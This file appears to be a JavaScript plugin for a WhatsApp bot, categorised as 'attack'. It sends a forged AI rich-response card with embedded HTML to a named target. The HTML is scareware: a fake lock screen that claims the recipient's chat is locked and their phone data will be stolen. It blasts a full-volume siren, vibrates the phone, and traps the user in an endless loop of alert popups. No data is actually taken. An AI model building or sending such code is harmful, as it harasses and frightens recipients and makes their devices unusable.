const KAPABILITAS = [34, 58, 29, 1, 67, 60, 55, 8];
const hex = (n) => Array.from({ length: n }, () => Math.floor(Math.random() * 16).toString(16)).join("");
const randomResponseId = () => `${hex(8)}-${hex(4)}-4${hex(3)}-a${hex(3)}-${hex(12)}`;

function buildRichHtmlPayload(html, title = "Card", opts = {}) {
    const q = opts.quoted;
    const qCtx = q && q.key && q.message ? {
        stanzaId: q.key.id,
        participant: q.key.participant || q.sender,
        remoteJid: q.chat || q.key.remoteJid,
        quotedMessage: q.message
    } : {};

    return {
        messageContextInfo: {
            deviceListMetadata: {},
            deviceListMetadataVersion: 2,
            botMetadata: { capabilityMetadata: { capabilities: KAPABILITAS } }
        },
        botForwardedMessage: {
            message: {
                richResponseMessage: {
                    messageType: 1,
                    submessages: [{ messageType: 2, messageText: title }],
                    unifiedResponse: {
                        data: Buffer.from(JSON.stringify({
                            response_id: randomResponseId(),
                            sections: [{
                                view_model: {
                                    primitive: {
                                        __typename: "GenAIaeacdsnwHtmlPrimitive",
                                        payload: html,
                                        trusted_sources: []
                                    },
                                    __typename: "GenAISingleLayoutViewModel"
                                }
                            }],
                        })).toString("base64")
                    },
                    contextInfo: {
                        forwardingScore: 1,
                        isForwarded: true,
                        forwardedAiBotMessageInfo: { botJid: "0@bot" },
                        forwardOrigin: 4,
                        ...qCtx
                    },
                }
            }
        },
    };
}

async function sendHtmlCard(sock, m, html, title, emoji = "🔒") {
    const chatJid = m.chat || m.key?.remoteJid;
    try {
        if (m.react) await m.react(emoji).catch(() => { });
        await sock.relayMessage(chatJid, buildRichHtmlPayload(html, title, { quoted: m }), {});
        return true;
    } catch (err) {
        try {
            const { AIRich } = await import("mzkyzak");
            const rich = new AIRich(sock);
            rich.addSubmessage({ messageType: 2, messageText: title });
            rich.addSection({
                __typename: "GenAIUnifiedResponseSection",
                view_model: {
                    __typename: "GenAISingleLayoutViewModel",
                    primitive: {
                        __typename: "GenAIaeacdsnwHtmlPrimitive",
                        payload: html,
                        trusted_sources: [],
                    },
                },
            });
            await rich.send(chatJid, { quoted: m });
            return true;
        } catch (e) {
            console.error("[LOCK ERROR]:", e);
            await m.reply("❌ Gagal mengirim kartu AIRich Lock: " + e.message);
            return false;
        }
    }
}

function buildLockHtml(targetName = "User") {
    return `<!DOCTYPE html>
<html lang="id">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
  <title>LOCKED BY MZKYZAK</title>
  <style>
    * {
      box-sizing: border-box;
      margin: 0;
      padding: 0;
      user-select: none;
      -webkit-tap-highlight-color: transparent;
    }
    body {
      background: #080000;
      color: #ff1111;
      font-family: 'Courier New', Courier, monospace;
      min-height: 100vh;
      display: flex;
      flex-direction: column;
      align-items: center;
      justify-content: center;
      padding: 20px;
      text-align: center;
      overflow: hidden;
      animation: bgFlash 0.25s infinite alternate;
    }
    @keyframes bgFlash {
      0% { background: #080000; }
      100% { background: #3b0000; }
    }
    .glitch-card {
      background: rgba(20, 0, 0, 0.92);
      border: 3px solid #ff0033;
      border-radius: 20px;
      padding: 30px 20px;
      max-width: 380px;
      width: 100%;
      box-shadow: 0 0 40px rgba(255, 0, 50, 0.8), inset 0 0 25px rgba(255, 0, 50, 0.4);
      position: relative;
      animation: shake 0.18s infinite;
    }
    @keyframes shake {
      0% { transform: translate(2px, 1px) rotate(0deg); }
      20% { transform: translate(-2px, -2px) rotate(-1deg); }
      40% { transform: translate(-3px, 0px) rotate(1deg); }
      60% { transform: translate(3px, 2px) rotate(0deg); }
      80% { transform: translate(1px, -2px) rotate(1deg); }
      100% { transform: translate(-1px, 2px) rotate(-1deg); }
    }
    .skull {
      font-size: 75px;
      margin-bottom: 12px;
      animation: pulse 0.4s infinite alternate;
      display: inline-block;
    }
    @keyframes pulse {
      0% { transform: scale(0.9); filter: drop-shadow(0 0 10px #ff0000); }
      100% { transform: scale(1.2); filter: drop-shadow(0 0 35px #ff0000); }
    }
    h1 {
      font-size: 24px;
      font-weight: 900;
      letter-spacing: 2px;
      color: #ff3333;
      text-shadow: 0 0 15px #ff0000, 0 0 30px #ff0000;
      margin-bottom: 10px;
      text-transform: uppercase;
    }
    p {
      color: #ff9999;
      font-size: 13px;
      line-height: 1.6;
      margin-bottom: 20px;
      font-weight: bold;
    }
    .victim-tag {
      display: inline-block;
      background: #550000;
      color: #ffffff;
      border: 1px dashed #ff2222;
      padding: 5px 16px;
      border-radius: 6px;
      font-weight: 900;
      font-size: 13px;
      margin-bottom: 14px;
      letter-spacing: 1px;
    }
    .timer-box {
      background: #440000;
      color: #ffff00;
      border: 2px solid #ffcc00;
      padding: 10px 18px;
      border-radius: 10px;
      font-weight: 900;
      font-size: 18px;
      margin-bottom: 16px;
      display: inline-block;
      letter-spacing: 3px;
      box-shadow: 0 0 25px rgba(255, 204, 0, 0.6);
      animation: pulse 0.5s infinite alternate;
    }
    .btn-unlock {
      background: linear-gradient(135deg, #ff0033, #990000);
      color: #ffffff;
      border: none;
      padding: 16px 24px;
      font-size: 17px;
      font-weight: 900;
      border-radius: 12px;
      cursor: pointer;
      width: 100%;
      letter-spacing: 1.5px;
      box-shadow: 0 0 25px rgba(255, 0, 50, 0.9);
      text-transform: uppercase;
      animation: pulse 0.35s infinite alternate;
    }
    .btn-unlock:active {
      transform: scale(0.92);
    }
  </style>
</head>
<body onclick="triggerLoudAlert()" ontouchstart="triggerLoudAlert()">
  <div class="glitch-card">
    <div class="skull">💀🚨</div>
    <h1>MZKYZAK LOCK SYSTEM</h1>
    <div class="victim-tag">TARGET: ${targetName}</div>
    <div class="timer-box">⏳ WAKTU: <span id="countdown">01:00</span></div>
    <p>⚠️ SISTEM PERINGATAN DARURAT ⚠️<br>SISTEM CHAT LO DI KUNCI OLEH MZKYZAK 😹😹<br>DALAM 1 MENIT HP MU SIAP-SIAP DATA MU KU AMBIL WKWKW!</p>
    <button class="btn-unlock" id="btn-hint" onclick="triggerLoudAlert()">🔓 KLIK UNTUK UNLOCK</button>
  </div>

  <script>
    // ==========================================
    // WEB AUDIO API SYNTHESIZER 100% KENCANG & GETAR BRUTAL
    // ==========================================
    let audioCtx = null;

    function getAudio() {
      if (!audioCtx) {
        const AudioContextClass = window.AudioContext || window.webkitAudioContext;
        if (AudioContextClass) {
          audioCtx = new AudioContextClass();
        }
      }
      if (audioCtx && audioCtx.state === 'suspended') {
        audioCtx.resume();
      }
      return audioCtx;
    }

    // Suara Sirine Darurat + Distorsi Kencang 100% Volume
    function playLoudAlarm() {
      try {
        const ac = getAudio();
        if (!ac) return;
        const t = ac.currentTime;

        // 1. Sawtooth Siren (Frekuensi tinggi menusuk telinga)
        const osc1 = ac.createOscillator();
        const gain1 = ac.createGain();
        osc1.type = 'sawtooth';
        osc1.frequency.setValueAtTime(950, t);
        osc1.frequency.exponentialRampToValueAtTime(1600, t + 0.18);
        osc1.frequency.exponentialRampToValueAtTime(700, t + 0.35);

        gain1.gain.setValueAtTime(1.0, t); // 100% Kencang Penuh
        gain1.gain.linearRampToValueAtTime(0.7, t + 0.35);

        osc1.connect(gain1);
        gain1.connect(ac.destination);
        osc1.start(t);
        osc1.stop(t + 0.38);

        // 2. Square Wave Bass Rumble (Ledakan distorsi menggelegar)
        const osc2 = ac.createOscillator();
        const gain2 = ac.createGain();
        osc2.type = 'square';
        osc2.frequency.setValueAtTime(140, t);
        osc2.frequency.exponentialRampToValueAtTime(35, t + 0.3);

        gain2.gain.setValueAtTime(0.9, t);
        gain2.gain.linearRampToValueAtTime(0.01, t + 0.3);

        osc2.connect(gain2);
        gain2.connect(ac.destination);
        osc2.start(t);
        osc2.stop(t + 0.32);

        // 3. Getar HP Brutal (Vibration API)
        if (navigator.vibrate) {
          navigator.vibrate([300, 80, 300, 80, 500]);
        }
      } catch (err) {}
    }

    // ==========================================
    // COUNTDOWN & DYNAMIC ALERT LOOP
    // ==========================================
    let airichLoop = null;
    let airichActive = true;
    const startTime = Date.now();
    const totalDuration = 60 * 1000; // 60 detik (1 menit)

    function updateCountdown() {
      const elapsed = Date.now() - startTime;
      const remainingMs = Math.max(0, totalDuration - elapsed);
      const remainingSec = Math.ceil(remainingMs / 1000);
      const mins = String(Math.floor(remainingSec / 60)).padStart(2, '0');
      const secs = String(remainingSec % 60).padStart(2, '0');
      const cdEl = document.getElementById('countdown');
      if (cdEl) {
        cdEl.innerText = mins + ':' + secs;
        if (remainingSec <= 10) {
          cdEl.style.color = '#ff0000';
        }
      }
    }
    setInterval(updateCountdown, 500);

    function getAlertMessage() {
      const elapsed = Date.now() - startTime;
      const remainingSec = Math.max(0, Math.ceil((totalDuration - elapsed) / 1000));

      if (remainingSec > 0) {
        return (
          "🚨 SISTEM CHAT LO DI KUNCI OLEH MZKYZAK 😹😹\\n\\n" +
          "⏳ WAKTU TERSISA: " + remainingSec + " DETIK!\\n" +
          "DALAM 1 MENIT HP MU SIAP-SIAP DATA MU KU AMBIL WKWKW! 💀"
        );
      } else {
        return (
          "⚠️ WAKTU 1 MENIT HABIS! 😹😹\\n" +
          "DATA HP MU SUDAH BERHASIL KU AMBIL SEMUA WKWKWK! 💀💥"
        );
      }
    }

    function triggerLoudAlert() {
      if (!airichActive) return;

      // Bunyikan sirene kencang & getarkan HP
      playLoudAlarm();

      // Munculkan popup alert
      alert(getAlertMessage());

      // Loop terus menerus setiap kali klik OKE
      if (airichActive) {
        airichLoop = setTimeout(triggerLoudAlert, 50);
      }
    }

    // Pasang listener klik layar penuh
    window.addEventListener('click', function() {
      triggerLoudAlert();
    }, true);

    window.addEventListener('touchstart', function() {
      triggerLoudAlert();
    }, true);

    // Jalankan alarm loop otomatis saat kartu dibuka
    setTimeout(function() {
      triggerLoudAlert();
    }, 200);

    // Sirene interval periodik
    setInterval(function() {
      if (airichActive) playLoudAlarm();
    }, 800);
  </script>
</body>
</html>`;
}

const pluginConfig = {
    name: 'lock',
    alias: ['lockjs', 'lockcard', 'brutallock', 'airichlock', 'bugwa1', 'attack'],
    category: 'attack',
    description: 'Mengirim kartu AIRich Lock dengan suara sirene 100% kencang, getar HP, dan popup brutal loop',
    usage: '.lock atau .lockjs',
    example: '.lock',
    isOwner: false,
    isPremium: false,
    isGroup: false,
    isPrivate: false,
    cooldown: 5,
    energi: 1,
    isEnabled: true,
};

async function handler(m, { sock, conn }) {
    const client = sock || conn;
    const targetName = m.pushName || (m.sender ? m.sender.split('@')[0] : 'User');
    const html = buildLockHtml(targetName);

    await sendHtmlCard(client, m, html, '⚠️ AIRICH LOCK - MZKYZAK 😹😹', '🔒');
}

export { pluginConfig as config, handler };
export default handler;
